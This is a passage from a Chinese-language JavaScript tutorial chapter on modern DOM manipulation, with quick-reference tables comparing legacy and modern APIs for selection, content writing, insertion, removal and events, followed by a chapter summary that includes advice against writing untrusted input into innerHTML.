| `nextSibling` / `previousSibling` | `nextElementSibling` / `previousElementSibling` | 同上, 误捕获文本节点 |
| `appendChild(node)` | `append(node)` / `after(node)` | 只接受单节点, 无法混合插入字符串, API 语义不直观 |
| `insertBefore(node, ref)` | `before(node)` / `prepend(node)` | 必须持有父节点引用, 语义冗余 |
| `parentNode.removeChild(el)` | `el.remove()` | 需要两步操作 (先取父节点), 语义冗余 |
| `el.innerHTML = userData` | `el.textContent = userData` | 直接拼接用户数据导致 XSS 漏洞 |
| `innerText` (读取操作) | `textContent` | 读取时强制触发同步 Layout, 有性能开销 |
| `el.getAttribute("data-id")` | `el.dataset.id` | 冗长, 无法享受驼峰自动转换的便利 |
| `addEventListener(e, fn, false)` | `addEventListener(e, fn, { passive: true })` | 布尔第三参数无法声明 passive, 滚动性能差 |
| `scroll` 事件 + `getBoundingClientRect()` | `IntersectionObserver` | 在主线程同步触发 Layout, 高频滚动导致 Jank |

### 7.2 元素检索速查

| 方法 | 返回类型 | 动态/静态 | 作用域 |
|---|---|---|---|
| `document.querySelector(sel)` | `Element \| null` | 静态 | 全局 |
| `document.querySelectorAll(sel)` | `NodeList` (静态快照) | 静态 | 全局 |
| `element.querySelector(sel)` | `Element \| null` | 静态 | 以 element 为根 |
| `element.closest(sel)` | `Element \| null` | 静态 | 向上遍历祖先链 |
| `element.matches(sel)` | `Boolean` | - | 检查自身是否匹配 |

### 7.3 内容读写速查

| 属性/方法 | 安全性 | 触发 Layout | 适用场景 |
|---|---|---|---|
| `textContent` (写) | ✅ 自动转义 | 否 | 写入纯文本, 防 XSS 首选 |
| `textContent` (读) | ✅ 安全 | 否 | 读取含隐藏元素的所有文本 |
| `innerText` (读) | ✅ 安全 | **是** | 读取用户可见文本 (谨慎使用) |
| `innerHTML` (写) | ⚠️ 危险 | 是 | 仅用于可信的静态 HTML 片段 |
| `insertAdjacentHTML` | ⚠️ 需配合转义 | 是 | 在精准位置插入 HTML 结构 |
| `dataset.key` | ✅ 安全 | 否 | 读写 `data-*` 自定义属性 |
| `classList.toggle/add/remove` | ✅ 安全 | 否 (结构) | 通过类名管理元素状态 |

### 7.4 结构增删速查

| 操作 | 现代 API | 旧式 API |
|---|---|---|
| 内部末尾追加 | `parent.append(node)` | `parent.appendChild(node)` |
| 内部开头插入 | `parent.prepend(node)` | `parent.insertBefore(node, parent.firstChild)` |
| 兄弟节点前插入 | `el.before(node)` | `el.parentNode.insertBefore(node, el)` |
| 兄弟节点后插入 | `el.after(node)` | `el.parentNode.insertBefore(node, el.nextSibling)` |
| 删除元素 | `el.remove()` | `el.parentNode.removeChild(el)` |
| 批量插入 (性能) | `DocumentFragment` + `append` | `DocumentFragment` + `appendChild` |

### 7.5 常用事件类型速查

| 分类 | 事件名 | 触发时机 | 常用配置 |
|---|---|---|---|
| 鼠标 | `click` | 单击 | 委托到父容器 |
| 鼠标 | `dblclick` | 双击 | - |
| 鼠标 | `mouseover` / `mouseout` | 鼠标进入/离开 (含子元素) | - |
| 鼠标 | `mouseenter` / `mouseleave` | 鼠标进入/离开 (不冒泡) | - |
| 键盘 | `keydown` | 键盘按下 | `event.key` 判断按键 |
| 键盘 | `keyup` | 键盘释放 | - |
| 表单 | `input` | 每次值变化 | 实时校验 |
| 表单 | `change` | 失焦且值改变 | 终态校验 |
| 表单 | `submit` | 表单提交 | `preventDefault()` |
| 焦点 | `focus` / `blur` | 获得/失去焦点 (不冒泡) | - |
| 焦点 | `focusin` / `focusout` | 获得/失去焦点 (冒泡) | 委托友好 |
| 滚动 | `scroll` | 滚动中 | `{ passive: true }` |
| 生命周期 | `DOMContentLoaded` | HTML 解析完成 | 绑定在 `document` |
| 生命周期 | `load` | 所有资源加载完成 | 绑定在 `window` |
| 触摸 | `touchstart` / `touchend` | 触摸开始/结束 | `{ passive: true }` |
| 拖拽 | `dragstart` / `drop` | 拖拽开始/放置 | 需 `preventDefault()` |

---

## 本章总结

本章围绕"内存中的 DOM 树"这一核心心智模型, 系统梳理了现代 DOM 操纵的最佳实践:

1. **选取**: 统一使用 `querySelector` 系列 API, 避免动态集合的性能陷阱; 善用 `closest()` 实现从子向父的优雅导航。
2. **创建**: 先在内存中完整构建节点, 再一次性挂载; 批量插入时始终使用 `DocumentFragment` 将重排次数压缩为 1 次。
3. **内容**: 将 `textContent` 作为默认选项; 绝不拼接不受信任的用户输入到 `innerHTML`; 用 `dataset` 管理业务数据, 用 `classList` 管理视觉状态。
4. **删除**: 使用 `el.remove()`, 并在删除前清理外部引用, 防止内存泄漏。
5. **事件**: 优先使用事件委托减少监听器数量; 滚动类事件声明 `{ passive: true }` 解锁流畅度; 用 `once: true` 处理一次性逻辑。
6. **现代 API**: 以 `IntersectionObserver` 替代 `scroll` 事件实现懒加载, 将耗时计算彻底移出主线程。
